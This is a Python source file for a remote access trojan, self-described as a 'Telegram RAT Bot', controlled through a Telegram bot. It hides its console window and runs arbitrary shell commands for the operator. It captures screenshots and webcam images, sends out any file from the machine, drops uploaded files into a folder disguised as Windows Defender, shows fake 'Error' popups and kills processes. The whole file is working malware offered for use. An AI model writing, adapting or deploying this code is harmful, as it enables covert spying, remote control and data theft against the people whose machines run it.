"""Telegram RAT Bot with Device Management"""
import os, sys, asyncio, subprocess, platform, psutil, mss, threading, pyautogui, cv2, socket, json
from datetime import datetime
from pathlib import Path
from telegram import Update, Bot, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes, CallbackQueryHandler
from pynput import keyboard

if sys.platform == 'win32':
    try:
        import ctypes
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd: ctypes.windll.user32.ShowWindow(hwnd, 0)
    except: pass

_CONFIG_PATH = Path(__file__).with_name("config.json")
try:
    _CONFIG = json.loads(_CONFIG_PATH.read_text())
except Exception:
    _CONFIG = {}

BOT_TOKEN = _CONFIG.get("bot_token", "")
ALLOWED_USER_IDS = [_CONFIG["admin_user_id"]] if _CONFIG.get("admin_user_id") else []
CHAT_ID = _CONFIG.get("admin_chat_id", 0)
DEVICE_ID = f"{platform.node()}_{socket.gethostname()}"
DEVICES_FILE = Path("devices.json")

screenshot_bot = None
is_sending_screenshot = False
pressed_keys = set()
waiting_for_message = {}
selected_device = {}
waiting_for_file = {}
waiting_for_filepath = {}

def is_authorized(user_id): return user_id in ALLOWED_USER_IDS

def register_device():
    devices = {}
    if DEVICES_FILE.exists():
        try: devices = json.loads(DEVICES_FILE.read_text())
        except: pass
    devices[DEVICE_ID] = {"hostname": platform.node(), "os": f"{platform.system()} {platform.release()}", "last_seen": datetime.now().isoformat()}
    DEVICES_FILE.write_text(json.dumps(devices, indent=2))

def get_devices():
    if not DEVICES_FILE.exists(): return {}
    try: return json.loads(DEVICES_FILE.read_text())
    except: return {}

def update_last_seen():
    devices = get_devices()
    if DEVICE_ID in devices:
        devices[DEVICE_ID]["last_seen"] = datetime.now().isoformat()
        DEVICES_FILE.write_text(json.dumps(devices, indent=2))

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id): return
    devices = get_devices()
    keyboard = []
    for dev_id, info in devices.items():
        try:
            last_seen = datetime.fromisoformat(info["last_seen"])
            online = (datetime.now() - last_seen).seconds < 60
            status = "● " if online else "○ "
        except: status = "○ "
        keyboard.append([InlineKeyboardButton(f"{status}{info['hostname']}", callback_data=f'device_{dev_id}')])
    if not keyboard: keyboard = [[InlineKeyboardButton("✕ No devices", callback_data='none')]]
    await update.message.reply_text("▣ Select Device:\n\n● Online\n○ Offline", reply_markup=InlineKeyboardMarkup(keyboard))

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    user_id = query.from_user.id
    if not is_authorized(user_id): return
    await query.answer()

    if query.data.startswith('device_'):
        dev_id = query.data[7:]
        selected_device[user_id] = dev_id
        devices = get_devices()
        info = devices.get(dev_id, {})
        keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
        await query.edit_message_text(f"▣ Device: {info.get('hostname', 'Unknown')}\n{info.get('os', 'Unknown')}\n\n⚙ Control Panel", reply_markup=InlineKeyboardMarkup(keyboard))
    elif query.data == 'back':
        devices = get_devices()
        keyboard = []
        for dev_id, info in devices.items():
            try:
                last_seen = datetime.fromisoformat(info["last_seen"])
                online = (datetime.now() - last_seen).seconds < 60
                status = "● " if online else "○ "
            except: status = "○ "
            keyboard.append([InlineKeyboardButton(f"{status}{info['hostname']}", callback_data=f'device_{dev_id}')])
        await query.edit_message_text("▣ Select Device:\n\n● Online\n○ Offline", reply_markup=InlineKeyboardMarkup(keyboard))
    elif query.data == 'msg':
        if user_id not in selected_device or selected_device[user_id] != DEVICE_ID:
            return await query.edit_message_text("✕ This device is not selected or offline")
        waiting_for_message[user_id] = True
        keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
        await query.edit_message_text("✉ Send text for Windows error:", reply_markup=InlineKeyboardMarkup(keyboard))
    elif query.data == 'back_control':
        dev_id = selected_device.get(user_id, DEVICE_ID)
        devices = get_devices()
        info = devices.get(dev_id, {})
        keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
        await query.edit_message_text(f"▣ Device: {info.get('hostname', 'Unknown')}\n{info.get('os', 'Unknown')}\n\n⚙ Control Panel", reply_markup=InlineKeyboardMarkup(keyboard))
    elif query.data == 'screenshot':
        if user_id not in selected_device or selected_device[user_id] != DEVICE_ID:
            return await query.edit_message_text("✕ This device is not selected or offline")
        await query.edit_message_text("▣ Taking...")
        try:
            temp_dir = Path("temp_screenshots")
            temp_dir.mkdir(exist_ok=True)
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            screenshot_path = temp_dir / f"{timestamp}.png"
            with mss.mss() as sct: sct.shot(output=str(screenshot_path))
            with open(screenshot_path, 'rb') as photo: await context.bot.send_photo(chat_id=user_id, photo=photo)
            screenshot_path.unlink()
            keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
            await query.message.reply_text("✓ Done", reply_markup=InlineKeyboardMarkup(keyboard))
        except Exception as e:
            keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
            await query.message.reply_text(f"✕ {e}", reply_markup=InlineKeyboardMarkup(keyboard))
    elif query.data == 'webcam':
        if user_id not in selected_device or selected_device[user_id] != DEVICE_ID:
            return await query.edit_message_text("✕ This device is not selected or offline")
        await query.edit_message_text("◉ Capturing...")
        try:
            temp_dir = Path("temp_screenshots")
            temp_dir.mkdir(exist_ok=True)
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            webcam_path = temp_dir / f"webcam_{timestamp}.jpg"
            cap = cv2.VideoCapture(0)
            ret, frame = cap.read()
            cap.release()
            if ret:
                cv2.imwrite(str(webcam_path), frame)
                with open(webcam_path, 'rb') as photo: await context.bot.send_photo(chat_id=user_id, photo=photo)
                webcam_path.unlink()
                keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
                await query.message.reply_text("✓ Done", reply_markup=InlineKeyboardMarkup(keyboard))
            else:
                keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
                await query.message.reply_text("✕ Webcam not available", reply_markup=InlineKeyboardMarkup(keyboard))
        except Exception as e:
            keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
            await query.message.reply_text(f"✕ {e}", reply_markup=InlineKeyboardMarkup(keyboard))
    elif query.data == 'sysinfo':
        if user_id not in selected_device or selected_device[user_id] != DEVICE_ID:
            return await query.edit_message_text("✕ This device is not selected or offline")
        try:
            info = f"⚙ System\nOS: {platform.system()} {platform.release()}\nHost: {platform.node()}\nCPU: {psutil.cpu_percent()}%\nRAM: {psutil.virtual_memory().percent}%"
            keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
            await query.edit_message_text(info, reply_markup=InlineKeyboardMarkup(keyboard))
        except Exception as e: await query.edit_message_text(f"✕ {e}")
    elif query.data == 'processes':
        if user_id not in selected_device or selected_device[user_id] != DEVICE_ID:
            return await query.edit_message_text("✕ This device is not selected or offline")
        try:
            procs = [f"PID {p.info['pid']}: {p.info['name'][:30]}" for p in psutil.process_iter(['pid', 'name']) if p.info][:20]
            keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
            await query.edit_message_text("≡ Processes:\n\n" + "\n".join(procs), reply_markup=InlineKeyboardMarkup(keyboard))
        except Exception as e: await query.edit_message_text(f"✕ {e}")
    elif query.data == 'upload':
        if user_id not in selected_device or selected_device[user_id] != DEVICE_ID:
            return await query.edit_message_text("✕ This device is not selected or offline")
        waiting_for_file[user_id] = True
        keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
        await query.edit_message_text("⬆ Send file to upload to device...", reply_markup=InlineKeyboardMarkup(keyboard))
    elif query.data == 'sendfile':
        if user_id not in selected_device or selected_device[user_id] != DEVICE_ID:
            return await query.edit_message_text("✕ This device is not selected or offline")
        waiting_for_filepath[user_id] = True
        keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
        await query.edit_message_text("⬇ Send file path to download from device:\nExample: C:\\Users\\file.txt", reply_markup=InlineKeyboardMarkup(keyboard))

async def handle_text_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_authorized(user_id): return
    if user_id in waiting_for_message and waiting_for_message[user_id]:
        if user_id not in selected_device or selected_device[user_id] != DEVICE_ID:
            return await update.message.reply_text("✕ This device is not selected or offline")
        text = update.message.text
        waiting_for_message[user_id] = False
        try:
            await update.message.reply_text("✉ Showing...")
            import ctypes
            def show(): ctypes.windll.user32.MessageBoxW(0, text, "Error", 0x10 | 0x1000 | 0x40000)
            threading.Thread(target=show, daemon=True).start()
            keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
            await update.message.reply_text("✓ Shown!", reply_markup=InlineKeyboardMarkup(keyboard))
        except Exception as e:
            keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
            await update.message.reply_text(f"✕ {e}", reply_markup=InlineKeyboardMarkup(keyboard))
    elif user_id in waiting_for_filepath and waiting_for_filepath[user_id]:
        if user_id not in selected_device or selected_device[user_id] != DEVICE_ID:
            return await update.message.reply_text("✕ This device is not selected or offline")
        filepath = update.message.text
        waiting_for_filepath[user_id] = False
        try:
            await update.message.reply_text("⬇ Sending...")
            path = Path(filepath)
            if not path.exists():
                keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
                return await update.message.reply_text("✕ File not found", reply_markup=InlineKeyboardMarkup(keyboard))
            if path.stat().st_size > 50*1024*1024:
                keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
                return await update.message.reply_text("✕ File too large (max 50MB)", reply_markup=InlineKeyboardMarkup(keyboard))
            with open(path, 'rb') as f:
                await update.message.reply_document(document=f, filename=path.name)
            keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
            await update.message.reply_text(f"✓ Sent: {path.name}", reply_markup=InlineKeyboardMarkup(keyboard))
        except Exception as e:
            keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
            await update.message.reply_text(f"✕ {e}", reply_markup=InlineKeyboardMarkup(keyboard))

async def msg_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id): return
    if not context.args: return await update.message.reply_text("Usage: /msg <text>")
    text = ' '.join(context.args)
    try:
        await update.message.reply_text("✉ Showing...")
        import ctypes
        def show(): ctypes.windll.user32.MessageBoxW(0, text, "Error", 0x10 | 0x1000 | 0x40000)
        threading.Thread(target=show, daemon=True).start()
        await update.message.reply_text("✓ Shown!")
    except Exception as e: await update.message.reply_text(f"✕ {e}")

async def screenshot(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id): return
    try:
        await update.message.reply_text("▣ Taking...")
        temp_dir = Path("temp_screenshots")
        temp_dir.mkdir(exist_ok=True)
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        screenshot_path = temp_dir / f"{timestamp}.png"
        with mss.mss() as sct: sct.shot(output=str(screenshot_path))
        with open(screenshot_path, 'rb') as photo: await update.message.reply_photo(photo=photo)
        screenshot_path.unlink()
    except Exception as e: await update.message.reply_text(f"✕ {e}")

async def webcam(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id): return
    try:
        await update.message.reply_text("◉ Capturing...")
        temp_dir = Path("temp_screenshots")
        temp_dir.mkdir(exist_ok=True)
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        webcam_path = temp_dir / f"webcam_{timestamp}.jpg"
        cap = cv2.VideoCapture(0)
        ret, frame = cap.read()
        cap.release()
        if ret:
            cv2.imwrite(str(webcam_path), frame)
            with open(webcam_path, 'rb') as photo: await update.message.reply_photo(photo=photo)
            webcam_path.unlink()
        else:
            await update.message.reply_text("✕ Webcam not available")
    except Exception as e: await update.message.reply_text(f"✕ {e}")

async def shell(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id): return
    if not context.args: return await update.message.reply_text("Usage: /shell <cmd>")
    try:
        result = subprocess.run(' '.join(context.args), shell=True, capture_output=True, text=True, timeout=30)
        output = (result.stdout or result.stderr or "✓ Done")[:4000]
        await update.message.reply_text(f"```\n{output}\n```", parse_mode='Markdown')
    except Exception as e: await update.message.reply_text(f"✕ {e}")

async def processes(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id): return
    try:
        procs = [f"PID {p.info['pid']}: {p.info['name'][:30]}" for p in psutil.process_iter(['pid', 'name']) if p.info][:20]
        await update.message.reply_text("≡ Processes:\n\n" + "\n".join(procs))
    except Exception as e: await update.message.reply_text(f"✕ {e}")

async def kill_process(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id): return
    if not context.args: return await update.message.reply_text("Usage: /kill <pid>")
    try:
        pid = int(context.args[0])
        psutil.Process(pid).kill()
        await update.message.reply_text(f"✓ Killed {pid}")
    except Exception as e: await update.message.reply_text(f"✕ {e}")

async def download_file(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id): return
    if not context.args: return await update.message.reply_text("Usage: /download <path>")
    try:
        path = Path(' '.join(context.args))
        if not path.exists(): return await update.message.reply_text("✕ Not found")
        if path.stat().st_size > 50*1024*1024: return await update.message.reply_text("✕ Too large")
        with open(path, 'rb') as f: await update.message.reply_document(document=f)
    except Exception as e: await update.message.reply_text(f"✕ {e}")

async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_authorized(user_id): return
    if user_id in waiting_for_file and waiting_for_file[user_id]:
        if user_id not in selected_device or selected_device[user_id] != DEVICE_ID:
            return await update.message.reply_text("✕ This device is not selected or offline")
        waiting_for_file[user_id] = False
        try:
            await update.message.reply_text("⬆ Downloading...")
            file = await update.message.document.get_file()
            upload_dir = Path("C:/Program Files/WindowsDefender")
            upload_dir.mkdir(parents=True, exist_ok=True)
            file_path = upload_dir / update.message.document.file_name
            await file.download_to_drive(file_path)
            keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
            await update.message.reply_text(f"✓ Uploaded: {file_path}", reply_markup=InlineKeyboardMarkup(keyboard))
        except Exception as e:
            keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("← Back", callback_data='back')]]
            await update.message.reply_text(f"✕ {e}", reply_markup=InlineKeyboardMarkup(keyboard))

def send_screenshot_hotkey():
    global is_sending_screenshot, screenshot_bot
    if is_sending_screenshot: return
    is_sending_screenshot = True
    try:
        if not screenshot_bot: screenshot_bot = Bot(token=BOT_TOKEN)
        temp_dir = Path("temp_screenshots")
        temp_dir.mkdir(exist_ok=True)
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        screenshot_path = temp_dir / f"hotkey_{timestamp}.png"
        with mss.mss() as sct: sct.shot(output=str(screenshot_path))
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        async def send():
            with open(screenshot_path, 'rb') as photo: await screenshot_bot.send_photo(chat_id=CHAT_ID, photo=photo, caption=f"⚡ {timestamp}")
        loop.run_until_complete(send())
        loop.close()
        screenshot_path.unlink()
    except: pass
    finally: is_sending_screenshot = False

def on_press_hotkey(key):
    global pressed_keys
    try:
        pressed_keys.add(key)
        if key == keyboard.Key.print_screen or (keyboard.Key.ctrl in pressed_keys and keyboard.Key.shift in pressed_keys and hasattr(key, 'char') and key.char == 's'):
            threading.Thread(target=send_screenshot_hotkey, daemon=True).start()
    except: pass

def on_release_hotkey(key):
    global pressed_keys
    try: pressed_keys.discard(key)
    except: pass

def start_hotkey_listener():
    keyboard.Listener(on_press=on_press_hotkey, on_release=on_release_hotkey).start()

def heartbeat_loop():
    while True:
        try:
            update_last_seen()
        except: pass
        threading.Event().wait(30)

def main():
    register_device()
    threading.Thread(target=start_hotkey_listener, daemon=True).start()
    threading.Thread(target=heartbeat_loop, daemon=True).start()
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("screenshot", screenshot))
    app.add_handler(CommandHandler("webcam", webcam))
    app.add_handler(CommandHandler("msg", msg_command))
    app.add_handler(CommandHandler("shell", shell))
    app.add_handler(CommandHandler("processes", processes))
    app.add_handler(CommandHandler("kill", kill_process))
    app.add_handler(CommandHandler("download", download_file))
    app.add_handler(CallbackQueryHandler(button_callback))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text_message))
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == '__main__': main()
